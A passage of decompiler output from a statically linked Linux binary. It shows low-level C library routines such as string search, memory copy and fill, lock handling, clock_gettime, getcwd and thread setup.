        else if ((ulong)(param_1 - lVar11) < uVar10) goto LAB_0040dd35;
      }
      bVar1 = *(byte *)(lVar11 + -1 + uVar10);
      if ((*(ulong *)(local_868 + (ulong)(bVar1 >> 6) * 8) >> ((ulong)bVar1 & 0x3f) & 1) == 0) {
        lVar11 = lVar11 + uVar10;
        uVar5 = 0;
        goto LAB_0040deb0;
      }
      uVar4 = uVar10 - auStack_848[bVar1];
      if (uVar4 == 0) break;
      if (uVar4 <= uVar5) {
        uVar4 = uVar5;
      }
      uVar5 = 0;
      lVar11 = lVar11 + uVar4;
      uVar4 = param_1 - lVar11;
      lVar9 = param_1;
    }
    uVar4 = uVar3;
    if (uVar3 <= uVar5) {
      uVar4 = uVar5;
    }
    bVar1 = param_2[uVar4];
    while (uVar8 = uVar3, bVar1 != 0) {
      if (*(byte *)(lVar11 + uVar4) != bVar1) {
        uVar5 = 0;
        lVar11 = lVar11 + (uVar4 - local_878);
        goto LAB_0040deb0;
      }
      uVar4 = uVar4 + 1;
      bVar1 = param_2[uVar4];
    }
    do {
      if (uVar8 <= uVar5) goto LAB_0040dd38;
      uVar8 = uVar8 - 1;
    } while (param_2[uVar8] == *(byte *)(lVar11 + uVar8));
    lVar11 = lVar11 + local_888;
    uVar5 = local_890;
  } while( true );
LAB_0040ddd1:
  lVar11 = 1;
  uVar4 = 0;
  uVar3 = 1;
  local_888 = 1;
  local_878 = 0xffffffffffffffff;
  do {
    if (param_2[uVar3] == (byte)uVar5) {
      if (lVar11 == local_888) {
        uVar3 = uVar4 + lVar11;
        goto LAB_0040de1a;
      }
      lVar11 = lVar11 + 1;
      uVar5 = lVar11 + uVar4;
    }
    else {
      if ((byte)uVar5 < param_2[uVar3]) {
        local_888 = uVar3 - local_878;
      }
      else {
        uVar3 = uVar4 + 1;
        local_888 = 1;
        local_878 = uVar4;
      }
LAB_0040de1a:
      lVar11 = 1;
      uVar5 = uVar3 + 1;
      uVar4 = uVar3;
    }
    uVar3 = uVar5;
    if (uVar10 <= uVar3) break;
    uVar5 = (ulong)param_2[local_878 + lVar11];
  } while( true );
  uVar3 = local_878 + 1;
  uVar5 = uVar8 + 1;
  if (uVar5 < uVar3) goto LAB_0040de6e;
  goto LAB_0040e09b;
}

// ---- FUN_0040e0c0 @ 0040e0c0 ----

uint * FUN_0040e0c0(uint *param_1,uint *param_2)

{
  byte *pbVar1;
  uint *puVar2;
  byte *pbVar3;
  ushort *puVar4;
  uint uVar5;
  uint uVar6;
  
  if ((byte)*param_2 == 0) {
    return param_1;
  }
  puVar2 = (uint *)FUN_0040d820();
  if (puVar2 != (uint *)0x0) {
    if (*(byte *)((long)param_2 + 1) != 0) {
      if (*(byte *)((long)puVar2 + 1) != 0) {
        if (*(byte *)((long)param_2 + 2) == 0) {
          uVar6 = (uint)(ushort)((ushort)*puVar2 << 8 | (ushort)*puVar2 >> 8);
          do {
            if ((ushort)((ushort)*param_2 << 8 | (ushort)*param_2 >> 8) == (ushort)uVar6) {
              return puVar2;
            }
            puVar4 = (ushort *)((long)puVar2 + 2);
            uVar6 = uVar6 << 8 | (uint)*(byte *)puVar4;
            puVar2 = (uint *)((long)puVar2 + 1);
          } while (*(byte *)puVar4 != 0);
        }
        else if (*(byte *)((long)puVar2 + 2) != 0) {
          if (*(byte *)((long)param_2 + 3) == 0) {
            puVar4 = (ushort *)((long)puVar2 + 2);
            uVar6 = (uint)*(byte *)((long)puVar2 + 1) << 0x10 |
                    (uint)*(byte *)((long)puVar2 + 2) << 8 | (uint)(byte)*puVar2 << 0x18;
            do {
              if (uVar6 == ((uint)*(byte *)((long)param_2 + 1) << 0x10 |
                            (uint)*(byte *)((long)param_2 + 2) << 8 | (uint)(byte)*param_2 << 0x18))
              {
                return (uint *)(puVar4 + -1);
              }
              pbVar3 = (byte *)((long)puVar4 + 1);
              puVar4 = (ushort *)((long)puVar4 + 1);
              uVar6 = (uVar6 | *pbVar3) << 8;
            } while (*pbVar3 != 0);
          }
          else if (*(byte *)((long)puVar2 + 3) != 0) {
            if ((byte)param_2[1] != 0) {
              puVar2 = (uint *)FUN_0040dc80(puVar2,param_2);
              return puVar2;
            }
            uVar6 = *param_2;
            uVar5 = *puVar2;
            pbVar3 = (byte *)((long)puVar2 + 3);
            uVar5 = uVar5 >> 0x18 | (uVar5 & 0xff0000) >> 8 | (uVar5 & 0xff00) << 8 | uVar5 << 0x18;
            do {
              if (uVar5 == (uVar6 >> 0x18 | (uVar6 & 0xff0000) >> 8 | (uVar6 & 0xff00) << 8 |
                           uVar6 << 0x18)) {
                return (uint *)(pbVar3 + -3);
              }
              pbVar1 = pbVar3 + 1;
              pbVar3 = pbVar3 + 1;
              uVar5 = uVar5 << 8 | (uint)*pbVar1;
            } while (*pbVar1 != 0);
          }
        }
      }
      puVar2 = (uint *)0x0;
    }
  }
  return puVar2;
}

// ---- FUN_0040e0d8 @ 0040e0d8 ----

uint * FUN_0040e0d8(undefined8 param_1,undefined8 param_2,uint *param_3)

{
  byte *pbVar1;
  uint *puVar2;
  byte *pbVar3;
  ushort *puVar4;
  uint uVar5;
  uint uVar6;
  
  puVar2 = (uint *)FUN_0040d820();
  if (puVar2 != (uint *)0x0) {
    if (*(byte *)((long)param_3 + 1) != 0) {
      if (*(byte *)((long)puVar2 + 1) != 0) {
        if (*(byte *)((long)param_3 + 2) == 0) {
          uVar6 = (uint)(ushort)((ushort)*puVar2 << 8 | (ushort)*puVar2 >> 8);
          do {
            if ((ushort)((ushort)*param_3 << 8 | (ushort)*param_3 >> 8) == (ushort)uVar6) {
              return puVar2;
            }
            puVar4 = (ushort *)((long)puVar2 + 2);
            uVar6 = uVar6 << 8 | (uint)*(byte *)puVar4;
            puVar2 = (uint *)((long)puVar2 + 1);
          } while (*(byte *)puVar4 != 0);
        }
        else if (*(byte *)((long)puVar2 + 2) != 0) {
          if (*(byte *)((long)param_3 + 3) == 0) {
            puVar4 = (ushort *)((long)puVar2 + 2);
            uVar6 = (uint)*(byte *)((long)puVar2 + 1) << 0x10 |
                    (uint)*(byte *)((long)puVar2 + 2) << 8 | (uint)(byte)*puVar2 << 0x18;
            do {
              if (uVar6 == ((uint)*(byte *)((long)param_3 + 1) << 0x10 |
                            (uint)*(byte *)((long)param_3 + 2) << 8 | (uint)(byte)*param_3 << 0x18))
              {
                return (uint *)(puVar4 + -1);
              }
              pbVar3 = (byte *)((long)puVar4 + 1);
              puVar4 = (ushort *)((long)puVar4 + 1);
              uVar6 = (uVar6 | *pbVar3) << 8;
            } while (*pbVar3 != 0);
          }
          else if (*(byte *)((long)puVar2 + 3) != 0) {
            if ((byte)param_3[1] != 0) {
              puVar2 = (uint *)FUN_0040dc80(puVar2,param_3);
              return puVar2;
            }
            uVar6 = *param_3;
            uVar5 = *puVar2;
            pbVar3 = (byte *)((long)puVar2 + 3);
            uVar5 = uVar5 >> 0x18 | (uVar5 & 0xff0000) >> 8 | (uVar5 & 0xff00) << 8 | uVar5 << 0x18;
            do {
              if (uVar5 == (uVar6 >> 0x18 | (uVar6 & 0xff0000) >> 8 | (uVar6 & 0xff00) << 8 |
                           uVar6 << 0x18)) {
                return (uint *)(pbVar3 + -3);
              }
              pbVar1 = pbVar3 + 1;
              pbVar3 = pbVar3 + 1;
              uVar5 = uVar5 << 8 | (uint)*pbVar1;
            } while (*pbVar1 != 0);
          }
        }
      }
      puVar2 = (uint *)0x0;
    }
  }
  return puVar2;
}

// ---- FUN_0040e220 @ 0040e220 ----

undefined8 * FUN_0040e220(undefined8 *param_1,undefined8 *param_2,ulong param_3)

{
  undefined8 *puVar1;
  ulong uVar2;
  uint uVar3;
  
  puVar1 = param_1;
  if (7 < param_3) {
    uVar2 = (ulong)param_1 & 7;
    while (uVar2 != 0) {
      *(undefined1 *)param_1 = *(undefined1 *)param_2;
      param_3 = param_3 - 1;
      uVar2 = (ulong)((long)param_1 + 1) & 7;
      param_1 = (undefined8 *)((long)param_1 + 1);
      param_2 = (undefined8 *)((long)param_2 + 1);
    }
  }
  for (uVar2 = param_3 >> 3; uVar2 != 0; uVar2 = uVar2 - 1) {
    *param_1 = *param_2;
    param_2 = param_2 + 1;
    param_1 = param_1 + 1;
  }
  uVar3 = (uint)param_3 & 7;
  if ((param_3 & 7) != 0) {
    do {
      *(undefined1 *)param_1 = *(undefined1 *)param_2;
      uVar3 = uVar3 - 1;
      param_2 = (undefined8 *)((long)param_2 + 1);
      param_1 = (undefined8 *)((long)param_1 + 1);
    } while (uVar3 != 0);
  }
  return puVar1;
}

// ---- FUN_0040e252 @ 0040e252 ----

undefined8 * FUN_0040e252(undefined8 *param_1,undefined8 *param_2,ulong param_3)

{
  undefined8 *puVar1;
  ulong uVar2;
  uint uVar3;
  undefined1 *puVar4;
  undefined1 *puVar5;
  
  if (param_3 <= (ulong)((long)param_1 - (long)param_2)) {
    puVar1 = param_1;
    if (7 < param_3) {
      uVar2 = (ulong)param_1 & 7;
      while (uVar2 != 0) {
        *(undefined1 *)param_1 = *(undefined1 *)param_2;
        param_3 = param_3 - 1;
        uVar2 = (ulong)((long)param_1 + 1) & 7;
        param_1 = (undefined8 *)((long)param_1 + 1);
        param_2 = (undefined8 *)((long)param_2 + 1);
      }
    }
    for (uVar2 = param_3 >> 3; uVar2 != 0; uVar2 = uVar2 - 1) {
      *param_1 = *param_2;
      param_2 = param_2 + 1;
      param_1 = param_1 + 1;
    }
    uVar3 = (uint)param_3 & 7;
    if ((param_3 & 7) != 0) {
      do {
        *(undefined1 *)param_1 = *(undefined1 *)param_2;
        uVar3 = uVar3 - 1;
        param_2 = (undefined8 *)((long)param_2 + 1);
        param_1 = (undefined8 *)((long)param_1 + 1);
      } while (uVar3 != 0);
    }
    return puVar1;
  }
  puVar4 = (undefined1 *)((long)param_2 + (param_3 - 1));
  puVar5 = (undefined1 *)((long)param_1 + (param_3 - 1));
  for (; param_3 != 0; param_3 = param_3 - 1) {
    *puVar5 = *puVar4;
    puVar4 = puVar4 + -1;
    puVar5 = puVar5 + -1;
  }
  return (undefined8 *)(puVar5 + 1);
}

// ---- FUN_0040e277 @ 0040e277 ----

byte * FUN_0040e277(byte *param_1,byte param_2,ulong param_3)

{
  long lVar1;
  uint uVar2;
  ulong uVar3;
  byte *pbVar4;
  
  lVar1 = (ulong)param_2 * 0x101010101010101;
  uVar2 = (uint)param_3;
  if (param_3 < 0x7f) {
    if (uVar2 != 0) {
      *param_1 = param_2;
      param_1[param_3 - 1] = param_2;
      if (2 < uVar2) {
        *(short *)(param_1 + 1) = (short)lVar1;
        *(short *)(param_1 + (param_3 - 3)) = (short)lVar1;
        if (6 < uVar2) {
          *(int *)(param_1 + 3) = (int)lVar1;
          *(int *)(param_1 + (param_3 - 7)) = (int)lVar1;
          if (0xe < uVar2) {
            *(long *)(param_1 + 7) = lVar1;
            *(long *)(param_1 + (param_3 - 0xf)) = lVar1;
            if (0x1e < uVar2) {
              *(long *)(param_1 + 0xf) = lVar1;
              *(long *)(param_1 + 0x17) = lVar1;
              *(long *)(param_1 + (param_3 - 0x1f)) = lVar1;
              *(long *)(param_1 + (param_3 - 0x17)) = lVar1;
              if (0x3e < uVar2) {
                *(long *)(param_1 + 0x1f) = lVar1;
                *(long *)(param_1 + 0x27) = lVar1;
                *(long *)(param_1 + 0x2f) = lVar1;
                *(long *)(param_1 + 0x37) = lVar1;
                *(long *)(param_1 + (param_3 - 0x3f)) = lVar1;
                *(long *)(param_1 + (param_3 - 0x37)) = lVar1;
                *(long *)(param_1 + (param_3 - 0x2f)) = lVar1;
                *(long *)(param_1 + (param_3 - 0x27)) = lVar1;
              }
            }
          }
        }
      }
    }
    return param_1;
  }
  *(long *)(param_1 + (param_3 - 8)) = lVar1;
  pbVar4 = param_1;
  if (((ulong)param_1 & 0xf) != 0) {
    uVar3 = (ulong)(-(int)param_1 & 0xf);
    *(long *)param_1 = lVar1;
    *(long *)(param_1 + 8) = lVar1;
    param_3 = param_3 - uVar3;
    pbVar4 = param_1 + uVar3;
  }
  for (param_3 = param_3 >> 3; param_3 != 0; param_3 = param_3 - 1) {
    *(long *)pbVar4 = lVar1;
    pbVar4 = pbVar4 + 8;
  }
  return param_1;
}

// ---- FUN_0040e340 @ 0040e340 ----
void FUN_0040e340(int *param_1)

{
  char cVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  
  cVar1 = DAT_00416163;
  if (DAT_00416163 != '\0') {
    LOCK();
    iVar5 = *param_1;
    if (iVar5 == 0) {
      *param_1 = -0x7fffffff;
      iVar5 = 0;
    }
    UNLOCK();
    if (cVar1 < '\0') {
      DAT_00416163 = '\0';
      if (iVar5 == 0) {
        return;
      }
    }
    else if (iVar5 == 0) {
      return;
    }
    iVar4 = 10;
    do {
      if (iVar5 < 0) {
        iVar3 = iVar5;
        iVar5 = iVar5 + 0x7fffffff;
      }
      else {
        iVar3 = iVar5 + -0x7fffffff;
      }
      LOCK();
      iVar2 = *param_1;
      if (iVar5 == iVar2) {
        *param_1 = iVar3;
        iVar2 = iVar5;
      }
      UNLOCK();
      if (iVar5 == iVar2) {
        return;
      }
      iVar4 = iVar4 + -1;
      iVar5 = iVar2;
    } while (iVar4 != 0);
    LOCK();
    iVar5 = *param_1;
    *param_1 = *param_1 + 1;
    UNLOCK();
    iVar5 = iVar5 + 1;
    do {
      iVar4 = iVar5;
      if (iVar5 < 0) {
        syscall();
        iVar4 = iVar5 + 0x7fffffff;
      }
      LOCK();
      iVar5 = *param_1;
      if (iVar4 == iVar5) {
        *param_1 = iVar4 + -0x80000000;
        iVar5 = iVar4;
      }
      UNLOCK();
    } while (iVar4 != iVar5);
  }
  return;
}

// ---- FUN_0040e420 @ 0040e420 ----
undefined1  [16] FUN_0040e420(uint *param_1,undefined8 param_2,undefined8 param_3)

{
  uint uVar1;
  ulong uVar2;
  undefined1 auVar3 [16];
  
  uVar2 = (ulong)*param_1;
  if ((int)*param_1 < 0) {
    LOCK();
    uVar1 = *param_1;
    uVar2 = (ulong)uVar1;
    *param_1 = *param_1 + 0x7fffffff;
    UNLOCK();
    if (uVar1 != 0x80000001) {
      uVar2 = 0xca;
      param_3 = 1;
      syscall();
    }
  }
  auVar3._8_8_ = param_3;
  auVar3._0_8_ = uVar2;
  return auVar3;
}

// ---- FUN_0040e470 @ 0040e470 ----

undefined1  [16]
FUN_0040e470(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  undefined1 auVar1 [16];
  
  syscall();
  auVar1._8_8_ = param_4;
  auVar1._0_8_ = param_1;
  return auVar1;
}

// ---- thunk_FUN_0040e470 @ 0040e4a0 ----

void thunk_FUN_0040e470(void)

{
  FUN_0040e470();
  return;
}

// ---- FUN_0040e4b0 @ 0040e4b0 ----

void FUN_0040e4b0(void)

{
  FUN_0040e5b0(&DAT_004165a0);
  return;
}

// ---- FUN_0040e4c0 @ 0040e4c0 ----

void FUN_0040e4c0(void)

{
  FUN_0040e530(&DAT_004165a0);
  return;
}

// ---- FUN_0040e4d0 @ 0040e4d0 ----

void FUN_0040e4d0(void)

{
  return;
}

// ---- FUN_0040e4e0 @ 0040e4e0 ----

void FUN_0040e4e0(undefined8 *param_1,undefined8 param_2,undefined8 param_3)

{
  *param_1 = param_2;
  param_1[1] = param_3;
  FUN_0040e4d0();
  return;
}

// ---- FUN_0040e4f0 @ 0040e4f0 ----

void FUN_0040e4f0(undefined8 *param_1,int param_2)

{
  FUN_0040e4d0();
  if (param_2 != 0) {
    (*(code *)*param_1)(param_1[1]);
    return;
  }
  return;
}

// ---- FUN_0040e530 @ 0040e530 ----
undefined8 FUN_0040e530(uint *param_1)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  
  do {
    uVar1 = *param_1;
    if (((uVar1 & 0x7fffffff) == 0x7fffffff) || (uVar3 = uVar1 - 1, (uVar1 & 0x7fffffff) == 1)) {
      uVar3 = 0;
    }
    LOCK();
    uVar2 = *param_1;
    if (uVar1 == uVar2) {
      *param_1 = uVar3;
      uVar2 = uVar1;
    }
    UNLOCK();
  } while (uVar1 != uVar2);
  if ((uVar3 == 0) && ((param_1[1] != 0 || ((int)uVar1 < 0)))) {
    syscall();
  }
  return 0;
}

// ---- FUN_0040e5b0 @ 0040e5b0 ----

void FUN_0040e5b0(undefined8 param_1)

{
  FUN_00411b80(param_1,0);
  return;
}

// ---- FUN_0040e5c0 @ 0040e5c0 ----

undefined8 FUN_0040e5c0(uint param_1,uint *param_2)

{
  long lVar1;
  undefined8 uVar2;
  long *in_FS_OFFSET;
  
  uVar2 = 0x16;
  if (param_1 < 3) {
    lVar1 = *in_FS_OFFSET;
    if (param_2 != (uint *)0x0) {
      *param_2 = (uint)*(byte *)(lVar1 + 0x40);
    }
    *(char *)(lVar1 + 0x40) = (char)param_1;
    uVar2 = 0;
  }
  return uVar2;
}

// ---- FUN_0040e5f0 @ 0040e5f0 ----

undefined8 FUN_0040e5f0(undefined4 param_1,undefined8 param_2)

{
  code *pcVar1;
  code *UNRECOVERED_JUMPTABLE;
  undefined8 uVar2;
  
  UNRECOVERED_JUMPTABLE = (code *)FUN_0040f5c0("LINUX_2.6","__vdso_clock_gettime");
  LOCK();
  pcVar1 = UNRECOVERED_JUMPTABLE;
  if ((code *)PTR_FUN_00416108 != FUN_0040e5f0) {
    pcVar1 = (code *)PTR_FUN_00416108;
  }
  PTR_FUN_00416108 = pcVar1;
  UNLOCK();
  if (UNRECOVERED_JUMPTABLE == (code *)0x0) {
    return 0xffffffda;
  }
  uVar2 = (*UNRECOVERED_JUMPTABLE)(param_1,param_2);
  return uVar2;
}

// ---- FUN_0040e640 @ 0040e640 ----
undefined8 FUN_0040e640(undefined8 param_1,undefined8 param_2)

{
  int iVar1;
  undefined8 uVar2;
  
  if (PTR_FUN_00416108 != (undefined *)0x0) {
    iVar1 = (*(code *)PTR_FUN_00416108)();
    if (iVar1 == 0) {
      return 0;
    }
    if (iVar1 == -0x16) {
      uVar2 = FUN_00402b60(0xffffffffffffffea);
      return uVar2;
    }
  }
  syscall();
  uVar2 = FUN_00402b60(0xe4,param_2);
  return uVar2;
}

// ---- FUN_0040e6d0 @ 0040e6d0 ----

void FUN_0040e6d0(undefined8 *param_1)

{
  long in_FS_OFFSET;
  undefined8 local_38 [3];
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  FUN_0040e640(0,local_38);
  if (param_1 != (undefined8 *)0x0) {
    *param_1 = local_38[0];
  }
  if (local_20 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  FUN_004027a0();
}

// ---- FUN_0040e720 @ 0040e720 ----

void FUN_0040e720(void)

{
  int iVar1;
  
  FUN_0040ecf0();
  iVar1 = FUN_004092d0();
  iVar1 = thunk_FUN_0040e470(3,(long)iVar1,0,0,0,0,0);
  if (iVar1 == -4) {
    iVar1 = 0;
  }
  FUN_00402b60((long)iVar1);
  return;
}

// ---- FUN_0040e730 @ 0040e730 ----

void FUN_0040e730(void)

{
  int iVar1;
  
  iVar1 = FUN_004092d0();
  iVar1 = thunk_FUN_0040e470(3,(long)iVar1,0,0,0,0,0);
  if (iVar1 == -4) {
    iVar1 = 0;
  }
  FUN_00402b60((long)iVar1);
  return;
}

// ---- FUN_0040e770 @ 0040e770 ----

char * FUN_0040e770(char *param_1,long param_2)

{
  char *pcVar1;
  long lVar2;
  undefined4 *puVar3;
  char *pcVar4;
  char *pcVar5;
  char *pcVar6;
  long in_FS_OFFSET;
  undefined1 local_1028 [4088];
  undefined8 local_30;
  char acStack_28 [7];
  char local_21;
  long local_20;
  
  pcVar5 = acStack_28;
  pcVar4 = acStack_28;
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  if (param_1 == (char *)0x0) {
    pcVar1 = acStack_28;
    param_1 = acStack_28;
    while (pcVar5 != local_1028) {
      param_1 = pcVar1 + -0x1000;
      *(undefined8 *)(pcVar1 + -8) = *(undefined8 *)(pcVar1 + -8);
      pcVar5 = pcVar1 + -0x1000;
      pcVar1 = pcVar1 + -0x1000;
    }
    param_2 = 0x1000;
    pcVar1 = param_1;
    pcVar6 = param_1;
  }
  else {
    pcVar1 = acStack_28;
    pcVar6 = &local_21;
    if (param_2 == 0) {
      local_30 = 0x40e83d;
      puVar3 = (undefined4 *)FUN_00402840();
      param_1 = (char *)0x0;
      *puVar3 = 0x16;
      goto LAB_0040e7ca;
    }
  }
  pcVar4 = pcVar1;
  syscall();
  pcVar4[-8] = -0x4b;
  pcVar4[-7] = -0x19;
  pcVar4[-6] = '@';
  pcVar4[-5] = '\0';
  pcVar4[-4] = '\0';
  pcVar4[-3] = '\0';
  pcVar4[-2] = '\0';
  pcVar4[-1] = '\0';
  lVar2 = FUN_00402b60(0x4f,param_2);
  if (-1 < lVar2) {
    if ((lVar2 != 0) && (*param_1 == '/')) {
      if (param_1 == pcVar6) {
        pcVar4[-8] = 'X';
        pcVar4[-7] = -0x18;
        pcVar4[-6] = '@';
        pcVar4[-5] = '\0';
        pcVar4[-4] = '\0';
        pcVar4[-3] = '\0';
        pcVar4[-2] = '\0';
        pcVar4[-1] = '\0';
        param_1 = (char *)FUN_0040da30(param_1);
      }
      goto LAB_0040e7ca;
    }
    pcVar4[-8] = -0xb;
    pcVar4[-7] = -0x19;
    pcVar4[-6] = '@';
    pcVar4[-5] = '\0';
    pcVar4[-4] = '\0';
    pcVar4[-3] = '\0';
    pcVar4[-2] = '\0';
    pcVar4[-1] = '\0';
    puVar3 = (undefined4 *)FUN_00402840();
    *puVar3 = 2;
  }
  param_1 = (char *)0x0;
LAB_0040e7ca:
  if (local_20 != *(long *)(in_FS_OFFSET + 0x28)) {
    *(undefined **)(pcVar4 + -8) = &UNK_0040e865;
    FUN_004027a0();
  }
  return param_1;
}

// ---- FUN_0040e870 @ 0040e870 ----

undefined8 FUN_0040e870(void)

{
  syscall();
  return 0x27;
}

// ---- FUN_0040e880 @ 0040e880 ----

void FUN_0040e880(undefined8 param_1,undefined8 param_2,int param_3)

{
  syscall();
  FUN_00402b60(8,param_2,(long)param_3);
  return;
}

// ---- FUN_0040e8a0 @ 0040e8a0 ----
void FUN_0040e8a0(undefined8 param_1,undefined1 *param_2,long param_3)

{
  undefined4 uVar1;
  long in_FS_OFFSET;
  undefined1 local_11;
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  if (param_3 == 0) {
    param_2 = &local_11;
  }
  syscall();
  uVar1 = 0x59;
  if (param_2 == &local_11) {
    uVar1 = 0;
  }
  FUN_00402b60(uVar1);
  if (local_10 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004027a0();
  }
  return;
}

// ---- FUN_0040e910 @ 0040e910 ----

ulong FUN_0040e910(ulong param_1)

{
  int iVar1;
  ulong uVar2;
  long in_FS_OFFSET;
  ulong local_28 [3];
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  local_28[0] = param_1 & 0xffffffff;
  local_28[1] = 0;
  iVar1 = FUN_00411c40(local_28,local_28);
  uVar2 = 0;
  if (iVar1 != 0) {
    uVar2 = local_28[0] & 0xffffffff;
  }
  if (local_10 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar2;
  }
  FUN_004027a0();
}

// ---- FUN_0040e970 @ 0040e970 ----

void FUN_0040e970(void)

{
  syscall();
  FUN_00402b60(0x57);
  return;
}

// ---- FUN_0040e990 @ 0040e990 ----

void FUN_0040e990(int param_1,undefined8 param_2,undefined8 param_3)

{
  undefined8 uVar1;
  
  uVar1 = thunk_FUN_0040e470(1,(long)param_1,param_2,param_3,0,0);
  FUN_00402b60(uVar1);
  return;
}

// ---- FUN_0040e9d0 @ 0040e9d0 ----

bool FUN_0040e9d0(uint param_1)

{
  return (param_1 | 0x20) - 0x61 < 0x1a || param_1 - 0x30 < 10;
}

// ---- FUN_0040ea00 @ 0040ea00 ----

uint FUN_0040ea00(uint param_1)

{
  uint uVar1;
  
  uVar1 = param_1 | 0x20;
  if (0x19 < param_1 - 0x41) {
    uVar1 = param_1;
  }
  return uVar1;
}

// ---- FUN_0040ea20 @ 0040ea20 ----

ulong FUN_0040ea20(undefined8 *param_1)

{
  long *plVar1;
  long *plVar2;
  ulong uVar3;
  
  uVar3 = -DAT_00416180 & (long)param_1 + DAT_00416178 + -200;
  if (DAT_00416170 != (long *)0x0) {
    plVar1 = DAT_00416170;
    plVar2 = param_1 + 1;
    do {
      *plVar2 = uVar3 - plVar1[5];
      FUN_0040e220(uVar3 - plVar1[5],plVar1[1],plVar1[2]);
      plVar1 = (long *)*plVar1;
      plVar2 = plVar2 + 1;
    } while (plVar1 != (long *)0x0);
  }
  *param_1 = DAT_00416188;
  *(undefined8 **)(uVar3 + 8) = param_1;
  return uVar3;
}

// ---- FUN_0040eab0 @ 0040eab0 ----
void FUN_0040eab0(long param_1)

{
  undefined8 uVar1;
  int iVar2;
  int *piVar3;
  long lVar4;
  ulong uVar5;
  long lVar6;
  undefined *puVar7;
  int *in_R8;
  int *piVar8;
  ulong in_R9;
  
  lVar4 = *(long *)(param_1 + 0x28);
  if (lVar4 != 0) {
    lVar6 = 0;
    piVar3 = *(int **)(param_1 + 0x18);
    piVar8 = (int *)0x0;
    do {
      while (iVar2 = *piVar3, in_R8 = piVar8, iVar2 == 6) {
        lVar6 = (long)*(int **)(param_1 + 0x18) - *(long *)(piVar3 + 4);
        piVar3 = (int *)((long)piVar3 + *(long *)(param_1 + 0x20));
        lVar4 = lVar4 + -1;
        if (lVar4 == 0) goto LAB_0040eb1c;
      }
      if (((iVar2 != 2) && (in_R8 = piVar3, iVar2 != 7)) && (in_R8 = piVar8, iVar2 == 0x6474e551)) {
        uVar5 = *(ulong *)(piVar3 + 10);
        in_R9 = (ulong)DAT_00416110;
        if (in_R9 < uVar5) {
          in_R9 = 0x800000;
          if (0x800000 < uVar5) {
            uVar5 = 0x800000;
          }
          DAT_00416110 = (uint)uVar5;
        }
      }
      piVar3 = (int *)((long)piVar3 + *(long *)(param_1 + 0x20));
      lVar4 = lVar4 + -1;
      piVar8 = in_R8;
    } while (lVar4 != 0);
LAB_0040eb1c:
    if (in_R8 != (int *)0x0) {
      _DAT_004165f0 = *(undefined8 *)(in_R8 + 8);
      DAT_004165e8 = lVar6 + *(long *)(in_R8 + 4);
      DAT_004165f8 = *(long *)(in_R8 + 10);
      DAT_00416600 = *(ulong *)(in_R8 + 0xc);
      DAT_00416188 = 1;
      DAT_00416170 = &DAT_004165e0;
    }
  }
  uVar5 = DAT_00416600 - 1;
  DAT_004165f8 = (-(DAT_004165e8 + DAT_004165f8) & uVar5) + DAT_004165f8;
  lVar4 = DAT_00416600 + 0xdf;
  if (DAT_00416600 < 8) {
    DAT_00416600 = 8;
    lVar4 = 0xe7;
  }
  puVar7 = &DAT_00416620;
  DAT_00416178 = DAT_004165f8 + lVar4 & 0xfffffffffffffff8;
  if (0x150 < DAT_00416178) {
    in_R9 = 0;
    in_R8 = (int *)0xffffffffffffffff;
    lVar4 = 3;
    syscall();
    puVar7 = (undefined *)0x9;
  }
  DAT_00416180 = DAT_00416600;
  _DAT_00416608 = DAT_004165f8;
  lVar4 = FUN_0040ea20(puVar7,DAT_00416178,lVar4,uVar5,in_R8,in_R9);
  *(long *)lVar4 = lVar4;
  iVar2 = FUN_00411c2b(lVar4);
  if (-1 < iVar2) {
    if (iVar2 == 0) {
      DAT_00416160 = 1;
    }
    *(undefined4 *)(lVar4 + 0x38) = 2;
    syscall();
    *(undefined4 *)(lVar4 + 0x30) = 0xda;
    *(undefined **)(lVar4 + 0xa8) = &DAT_00416198;
    *(long *)(lVar4 + 0x88) = lVar4 + 0x88;
    uVar1 = DAT_00416138;
    *(long *)(lVar4 + 0x10) = lVar4;
    *(long *)(lVar4 + 0x18) = lVar4;
    *(undefined8 *)(lVar4 + 0x20) = uVar1;
    return;
  }
  do {
  } while( true );
}

// ---- FUN_0040ecf0 @ 0040ecf0 ----

void FUN_0040ecf0(void)

{
  syscall();
  do {
    syscall();
  } while( true );
}

// ---- FUN_0040ed40 @ 0040ed40 ----

ulong FUN_0040ed40(long param_1,uint param_2,int param_3,ulong param_4)

{
  byte bVar1;
  byte *pbVar2;
  undefined1 auVar3 [16];
  uint uVar4;
  int iVar5;
  long lVar6;
  ulong uVar7;
  ulong uVar8;
  undefined4 *puVar9;
  byte bVar10;
  ulong uVar11;
  ulong uVar12;
  uint uVar13;
  ulong uVar14;
  uint uVar15;
  int local_3c;
  
  if ((0x24 < param_2) || (param_2 == 1)) goto LAB_0040eea1;
  do {
    pbVar2 = *(byte **)(param_1 + 8);
    if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
      uVar4 = FUN_0040f500(param_1);
    }
    else {
      *(byte **)(param_1 + 8) = pbVar2 + 1;
      uVar4 = (uint)*pbVar2;
    }
  } while ((uVar4 - 9 < 5) || (uVar4 == 0x20));
  local_3c = 0;
  if ((uVar4 - 0x2b & 0xfffffffd) == 0) {
    pbVar2 = *(byte **)(param_1 + 8);
    local_3c = -(uint)(uVar4 == 0x2d);
    if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
      uVar4 = FUN_0040f500(param_1);
    }
    else {
      *(byte **)(param_1 + 8) = pbVar2 + 1;
      uVar4 = (uint)*pbVar2;
    }
  }
  if ((param_2 & 0xffffffef) == 0) {
    if (uVar4 != 0x30) {
      bVar10 = (&DAT_004142e1)[(int)uVar4];
      if (param_2 == 0) {
        if (bVar10 < 10) goto LAB_0040ee18;
      }
      else if (bVar10 < 0x10) goto LAB_0040ef49;
LAB_0040ee88:
      if (-1 < *(long *)(param_1 + 0xc0)) {
        *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
      }
      FUN_0040f4c0(param_1,0);
LAB_0040eea1:
